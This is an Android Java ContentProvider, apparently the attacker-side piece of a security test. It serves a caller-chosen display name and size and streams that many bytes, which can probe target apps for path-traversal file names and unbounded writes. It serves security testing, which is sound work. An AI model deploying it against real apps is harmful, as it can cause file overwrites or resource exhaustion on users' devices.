package dev.darky.attacker;

import android.content.ContentProvider;
import android.content.ContentValues;
import android.database.Cursor;
import android.database.MatrixCursor;
import android.net.Uri;
import android.os.ParcelFileDescriptor;
import android.provider.OpenableColumns;
import android.util.Log;

import java.io.IOException;
import java.io.OutputStream;

public final class AttackProvider extends ContentProvider {
    private static final String TAG = "DARKY_ATTACKER";

    @Override
    public boolean onCreate() {
        return true;
    }

    @Override
    public Cursor query(Uri uri, String[] projection, String selection,
            String[] selectionArgs, String sortOrder) {
        String name = uri.getQueryParameter("name");
        if (name == null) {
            name = "attacker.bin";
        }
        long size = parseSize(uri);
        String[] columns = projection != null
                ? projection
                : new String[]{OpenableColumns.DISPLAY_NAME, OpenableColumns.SIZE};
        MatrixCursor cursor = new MatrixCursor(columns, 1);
        Object[] row = new Object[columns.length];
        for (int i = 0; i < columns.length; i++) {
            if (OpenableColumns.DISPLAY_NAME.equals(columns[i])) {
                row[i] = name;
            } else if (OpenableColumns.SIZE.equals(columns[i])) {
                row[i] = size;
            }
        }
        cursor.addRow(row);
        Log.i(TAG, "PROVIDER_QUERY name=" + name + " size=" + size);
        return cursor;
    }

    private static long parseSize(Uri uri) {
        String raw = uri.getQueryParameter("size");
        try {
            return raw == null ? 6L : Long.parseLong(raw);
        } catch (NumberFormatException ignored) {
            return 6L;
        }
    }

    @Override
    public String getType(Uri uri) {
        return "application/octet-stream";
    }

    @Override
    public ParcelFileDescriptor openFile(Uri uri, String mode)
            throws java.io.FileNotFoundException {
        long size = parseSize(uri);
        Log.i(TAG, "PROVIDER_OPEN size=" + size);
        try {
            final ParcelFileDescriptor[] pipe = ParcelFileDescriptor.createPipe();
            Thread writer = new Thread(new Runnable() {
                @Override
                public void run() {
                    long written = 0L;
                    byte[] buffer = new byte[64 * 1024];
                    if (size == 6L) {
                        buffer[0] = 'h';
                        buffer[1] = 'e';
                        buffer[2] = 'l';
                        buffer[3] = 'l';
                        buffer[4] = 'o';
                        buffer[5] = '\n';
                    }
                    try (OutputStream out =
                            new ParcelFileDescriptor.AutoCloseOutputStream(pipe[1])) {
                        while (written < size) {
                            int chunk = (int) Math.min(buffer.length, size - written);
                            out.write(buffer, 0, chunk);
                            written += chunk;
                            if (size == 6L) {
                                break;
                            }
                        }
                    } catch (IOException error) {
                        Log.i(TAG, "PROVIDER_WRITE_STOPPED written=" + written
                                + " reason=" + error.getClass().getSimpleName());
                        return;
                    }
                    Log.i(TAG, "PROVIDER_WRITE_DONE written=" + written);
                }
            }, "darky-attacker-provider-writer");
            writer.setDaemon(true);
            writer.start();
            return pipe[0];
        } catch (IOException error) {
            throw new java.io.FileNotFoundException("pipe failed: " + error);
        }
    }

    @Override
    public Uri insert(Uri uri, ContentValues values) {
        return null;
    }

    @Override
    public int delete(Uri uri, String selection, String[] selectionArgs) {
        return 0;
    }

    @Override
    public int update(Uri uri, ContentValues values, String selection, String[] selectionArgs) {
        return 0;
    }
}
